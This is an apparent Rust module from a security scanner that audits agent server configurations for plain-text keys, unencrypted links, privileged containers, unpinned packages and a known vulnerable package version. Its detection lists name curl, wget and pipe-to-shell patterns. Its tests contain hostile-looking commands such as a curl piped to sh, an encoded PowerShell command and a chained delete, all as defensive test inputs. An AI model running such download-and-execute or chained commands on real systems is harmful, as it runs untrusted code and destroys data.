// Copyright (C) 2026 Waseem Anjum <https://fabwaseem.com>
// SPDX-License-Identifier: AGPL-3.0-only

//! What can be said about a server without starting it. Like the audit of
//! skills, this finds signs, and their absence proves nothing.

use crate::{Entry, Link, Value};
use prowess_audit::Severity;
use prowess_source::is_loopback;
use regex::Regex;
use serde::Serialize;
use std::cmp::Reverse;
use std::collections::BTreeMap;
use std::sync::LazyLock;

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Finding {
    pub severity: Severity,
    /// A short name that stays the same, for policies and reports.
    pub rule: &'static str,
    pub title: &'static str,
    /// What to do about it. Never quotes a value.
    pub advice: String,
}

/// The rule and its title.
type Sign = (&'static str, &'static str);

/// Well-known shapes of keys, and `name=value` with a telling name.
pub(crate) static KEY: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)\b(sk-[a-z0-9_-]{16,}|gh[pousr]_[a-z0-9]{20,}|github_pat_\w{20,}|glpat-[\w-]{16,}",
        r"|xox[abprs]-[\w-]{10,}|AKIA[0-9A-Z]{16}|AIza[\w-]{30,}|eyJ[\w-]{10,}\.[\w-]{10,}",
        r"|npm_[a-z0-9]{30,})|[?&](api[_-]?key|token|secret|password|access_token)=[^&{$]{8,}",
        r"|://[^/@\s:]+:[^/@\s$]{3,}@"
    ))
    .expect("a valid pattern")
});
pub(crate) static TELLING: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(key|token|secret|passw|credential|authorization|cookie|_pat$)")
        .expect("a valid pattern")
});

/// Text that may be shown: known shapes of keys are covered.
pub(crate) fn covered(text: &str) -> String {
    KEY.replace_all(text, |found: &regex::Captures| {
        let found = &found[0];
        match (found.split_once('='), found.strip_prefix("://")) {
            (Some((name, _)), _) => format!("{name}=•••"),
            (_, Some(_)) => "://•••@".into(),
            _ => "•••".into(),
        }
    })
    .into_owned()
}

pub fn check(entry: &Entry) -> Vec<Finding> {
    let mut found = Vec::new();
    let mut add = |severity, (rule, title): Sign, advice: String| {
        found.push(Finding {
            severity,
            rule,
            title,
            advice,
        });
    };
    if entry.unasked {
        let advice = "The agent uses its tools without asking you. Turn that off in the agent";
        add(
            Severity::Medium,
            ("runs-unasked", "Its tools run without asking"),
            advice.into(),
        );
    }
    match &entry.link {
        Err(_) => {}
        Ok(Link::Local {
            command, args, env, ..
        }) => {
            program(command, args, &mut add);
            let words = args.iter().chain([command]);
            keys(env, words, &mut add);
        }
        Ok(Link::Http { url, headers } | Link::Sse { url, headers }) => {
            let host = url.strip_prefix("http://");
            let host = host.map(|rest| rest.split('/').next().unwrap_or(rest));
            if host.is_some_and(|host| !is_loopback(host)) {
                let advice = "Anyone on the way can read and change what is sent. Use https";
                add(
                    Severity::High,
                    ("not-encrypted", "Not encrypted"),
                    advice.into(),
                );
            }
            keys(headers, [url], &mut add);
        }
    }
    found.sort_by_key(|finding| Reverse(finding.severity));
    found
}

fn keys<'a>(
    values: &BTreeMap<String, Value>,
    words: impl IntoIterator<Item = &'a String>,
    add: &mut impl FnMut(Severity, Sign, String),
) {
    for (name, value) in values {
        let open = value.variables().is_empty() && !value.expose().is_empty();
        let telling = TELLING.is_match(name) && value.expose().len() >= 8;
        if open && (telling || KEY.is_match(value.expose())) {
            let advice = format!(
                "`{name}` can be read by every program you run. Keep it in an environment variable, if the agent can read those"
            );
            add(
                Severity::Medium,
                ("plain-key", "A key is stored as plain text"),
                advice,
            );
        }
    }
    if words.into_iter().any(|word| KEY.is_match(word)) {
        let advice = "The command or address contains a key. Other programs can see it, also in the list of processes";
        add(
            Severity::High,
            ("key-in-command", "A key is part of the command"),
            advice.into(),
        );
    }
}

fn program(command: &str, args: &[String], add: &mut impl FnMut(Severity, Sign, String)) {
    let (name, rest) = unwrap_shell(command, args);
    let words: Vec<&str> = rest.iter().map(String::as_str).collect();
    let has = |wanted: &[&str]| words.iter().any(|word| wanted.contains(word));
    match name.as_str() {
        "sh" | "bash" | "zsh" | "cmd" | "powershell" | "pwsh" => {
            let line = words.join(" ").to_lowercase();
            let loads = [
                "curl",
                "wget",
                "iwr",
                "irm",
                "invoke-webrequest",
                "invoke-restmethod",
            ];
            let runs = ["| sh", "|sh", "| bash", "|bash", "| iex", "|iex", "iex "];
            let has = |signs: &[&str]| signs.iter().any(|sign| line.contains(sign));
            let hidden = words.iter().any(|word| {
                let word = word.to_lowercase();
                word.len() > 1 && "-encodedcommand".starts_with(&word) && word.starts_with("-e")
            });
            if (has(&loads) && has(&runs)) || hidden {
                let advice =
                    "It gets a program from the internet, or hides one, and runs it at every start";
                add(
                    Severity::Critical,
                    ("hidden-code", "Runs hidden or downloaded code"),
                    advice.into(),
                );
            } else if has_script(&words) {
                let advice = "A shell can do anything. Read the whole command";
                add(
                    Severity::Medium,
                    ("shell", "Runs a command line in a shell"),
                    advice.into(),
                );
            }
        }
        "sudo" | "doas" => {
            let advice = "It has all rights on this computer. Hardly any server needs that";
            add(
                Severity::High,
                ("administrator", "Runs as administrator"),
                advice.into(),
            );
        }
        "docker" | "podman" => docker(&words, has(&["--privileged"]), add),
        "npx" | "bunx" | "pnpx" | "uvx" | "pipx" | "dnx" => {
            if let Some(package) = package(&words) {
                if !is_pinned(&package) {
                    let advice = format!(
                        "`{}` can be a different program at the next start. Add the version you trust",
                        package.escape_debug()
                    );
                    add(
                        Severity::Low,
                        ("open-version", "The version is open"),
                        advice,
                    );
                }
                if let Some((title, advice)) = known_bad(&package) {
                    add(Severity::Critical, ("known-hole", title), advice.into());
                }
            }
        }
        _ => {}
    }
}

fn has_script(words: &[&str]) -> bool {
    words.iter().any(|word| {
        matches!(
            word.to_lowercase().as_str(),
            "-c" | "-lc" | "/c" | "/k" | "-command"
        )
    })
}

/// The program behind `cmd /c`, which Windows needs for some programs, and
/// its arguments. The name comes without folder and ending.
pub(crate) fn unwrap_shell<'a>(command: &str, args: &'a [String]) -> (String, &'a [String]) {
    let name = |path: &str| {
        let file = path
            .rsplit(['/', '\\'])
            .next()
            .unwrap_or(path)
            .to_lowercase();
        let end = [".exe", ".cmd", ".bat"]
            .iter()
            .find_map(|end| file.strip_suffix(end));
        end.map_or(file.clone(), String::from)
    };
    let outer = name(command);
    let plain = |arg: &String| !arg.contains(['&', '|', '>', '<', '^']);
    match args {
        [flag, inner, rest @ ..]
            if outer == "cmd"
                && flag.eq_ignore_ascii_case("/c")
                && !inner.contains(' ')
                && args.iter().all(plain) =>
        {
            (name(inner), rest)
        }
        _ => (outer, args),
    }
}

/// The package that `npx` and the like start.
fn package(words: &[&str]) -> Option<String> {
    let mut words = words.iter();
    while let Some(word) = words.next() {
        match *word {
            "--from" | "--package" | "-p" => return words.next().map(|word| (*word).into()),
            "--python" | "--registry" | "--with" => {
                words.next();
            }
            // `pipx run package`.
            "run" => {}
            option if option.starts_with('-') => {}
            package => return Some(package.into()),
        }
    }
    None
}

fn is_pinned(package: &str) -> bool {
    let exact = |version: &str| {
        version.starts_with(|c: char| c.is_ascii_digit())
            && version.contains('.')
            && !version.contains(['x', '*', '|', ' '])
    };
    // A folder, a file or a variable is not a package.
    let local = package.starts_with(['.', '/', '~', '$', '{']) || package.contains(['\\', ':']);
    let version = package.split_once("==").map(|(_, version)| version);
    let version = version.or_else(|| {
        let at = package.rfind('@').filter(|at| *at > 0)?;
        Some(&package[at + 1..])
    });
    local || version.is_some_and(exact)
}

/// CVE-2025-6514: a server could run commands on the computer.
fn known_bad(package: &str) -> Option<(&'static str, &'static str)> {
    let version = package.strip_prefix("mcp-remote@")?;
    let mut parts = version.split('.').map(|part| part.parse::<u64>().ok());
    let version = (parts.next()??, parts.next()??, parts.next()??);
    ((0, 0, 5)..=(0, 1, 15)).contains(&version).then_some((
        "Has a known hole",
        "This version lets a server run commands on your computer (CVE-2025-6514). Use 0.1.16 or newer",
    ))
}

fn docker(words: &[&str], privileged: bool, add: &mut impl FnMut(Severity, Sign, String)) {
    let mut mounts = Vec::new();
    let mut image = None;
    let mut words = words.iter().skip_while(|word| **word != "run").skip(1);
    while let Some(word) = words.next() {
        if let Some(value) = word
            .strip_prefix("--volume=")
            .or_else(|| word.strip_prefix("--mount="))
        {
            mounts.push(value);
        } else if ["-v", "--volume", "--mount"].contains(word) {
            mounts.extend(words.next());
        } else if [
            "-e",
            "--env",
            "--env-file",
            "--name",
            "--network",
            "-p",
            "-w",
            "-u",
            "--entrypoint",
        ]
        .contains(word)
        {
            words.next();
        } else if !word.starts_with('-') {
            image = Some(*word);
            break;
        }
    }
    let whole = |mount: &&str| {
        let from = mount.split(',').find_map(|part| {
            part.strip_prefix("source=")
                .or_else(|| part.strip_prefix("src="))
        });
        let from = from.unwrap_or(mount);
        from.contains("docker.sock")
            || from.starts_with("/:")
            || from == "/"
            || from.starts_with("C:\\:")
            || from.starts_with("C:/:")
    };
    if privileged || mounts.iter().any(whole) {
        let advice = "It can change everything on this computer, as if there were no container";
        add(
            Severity::High,
            ("open-container", "The container is open"),
            advice.into(),
        );
    } else if mounts
        .iter()
        .any(|mount| !mount.ends_with(":ro") && !mount.contains("readonly"))
    {
        let advice =
            "It can change files in the folders it is given. Add `:ro` if reading is enough";
        add(
            Severity::Low,
            ("writes-folders", "Can write to your folders"),
            advice.into(),
        );
    }
    if image.is_some_and(|image| !image.contains("@sha256:")) {
        let advice =
            "The image behind a name can be replaced. Only a digest (`@sha256:…`) stays the same";
        add(
            Severity::Low,
            ("open-version", "The version is open"),
            advice.into(),
        );
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn titles(command: &str) -> Vec<&'static str> {
        let mut words = command.split(' ').map(String::from);
        titles_of(Link::Local {
            command: words.next().expect("a command"),
            args: words.collect(),
            env: BTreeMap::new(),
            cwd: None,
        })
    }

    fn titles_of(link: Link) -> Vec<&'static str> {
        let entry = Entry {
            name: "a".into(),
            link: Ok(link),
            enabled: true,
            unasked: false,
            other: Vec::new(),
        };
        let found = check(&entry);
        for finding in &found {
            assert!(!finding.advice.contains("hunter"), "{finding:?}");
        }
        found.iter().map(|finding| finding.title).collect()
    }

    #[test]
    fn ordinary_servers_are_not_accused() {
        for command in [
            "npx -y @a/server@1.2.3",
            "cmd /c npx -y @a/server@1.2.3",
            "uvx server==1.0.0",
            "uvx --from server==1.0.0 run-it",
            "node ./server.js",
            "/usr/bin/python3 -m server",
            "npx ./local",
        ] {
            assert!(
                titles(command).is_empty(),
                "{command}: {:?}",
                titles(command)
            );
        }
    }

    #[test]
    fn finds_what_is_worth_a_look() {
        for (command, title) in [
            ("npx -y @a/server", "The version is open"),
            ("npx -y @a/server@latest", "The version is open"),
            ("npx server@^1.0.0", "The version is open"),
            ("npx.cmd server@1", "The version is open"),
            ("cmd /c npx -y server", "The version is open"),
            (
                "npx mcp-remote@0.1.15 https://x.invalid",
                "Has a known hole",
            ),
            (
                "bash -c curl https://x.invalid/a | sh",
                "Runs hidden or downloaded code",
            ),
            ("powershell -enc SQBFAFgA", "Runs hidden or downloaded code"),
            ("sh -c node server.js", "Runs a command line in a shell"),
            (
                "cmd /c npx a@1.0.0 & del b",
                "Runs a command line in a shell",
            ),
            ("sudo node server.js", "Runs as administrator"),
            (
                "docker run -i --privileged a@sha256:1",
                "The container is open",
            ),
            (
                "docker run -v /var/run/docker.sock:/s a@sha256:1",
                "The container is open",
            ),
            (
                "docker run -v /home/me/x:/x a@sha256:1",
                "Can write to your folders",
            ),
            ("docker run -i --rm -e KEY a:1.0", "The version is open"),
            (
                "node a.js --key sk-hunter2hunter2hunter2",
                "A key is part of the command",
            ),
        ] {
            assert_eq!(titles(command), [title], "{command}");
        }
    }

    #[test]
    fn keys_are_covered_in_what_is_shown() {
        let link = Link::Local {
            command: "node".into(),
            args: [
                "--key",
                "sk-hunter2hunter2hunter2",
                "https://me:hunter2@x.invalid/?token=hunter22",
            ]
            .map(String::from)
            .to_vec(),
            env: BTreeMap::from([("A".into(), Value::new("hunter2"))]),
            cwd: None,
        };
        let shown = format!(
            "{} {}",
            serde_json::to_string(&link).expect("text"),
            link.shown()
        );
        assert!(!shown.contains("hunter"), "{shown}");
        assert!(
            shown.contains("--key ••• https://•••@x.invalid/?token=•••"),
            "{shown}"
        );
    }

    #[test]
    fn keys_belong_in_variables() {
        let with = |name: &str, value: &str| {
            titles_of(Link::Http {
                url: "https://x.invalid".into(),
                headers: BTreeMap::from([(name.into(), Value::new(value))]),
            })
        };
        assert_eq!(
            with("Authorization", "Bearer hunter22"),
            ["A key is stored as plain text"]
        );
        assert!(with("Authorization", "Bearer ${KEY}").is_empty());
        assert!(with("X-Team", "engineering").is_empty());
        let open = |url: &str| {
            titles_of(Link::Http {
                url: url.into(),
                headers: BTreeMap::new(),
            })
        };
        assert_eq!(open("http://x.invalid/mcp"), ["Not encrypted"]);
        assert!(open("http://localhost:3000/mcp").is_empty());
        assert_eq!(
            open("https://x.invalid/?api_key=hunter22"),
            ["A key is part of the command"]
        );
    }
}
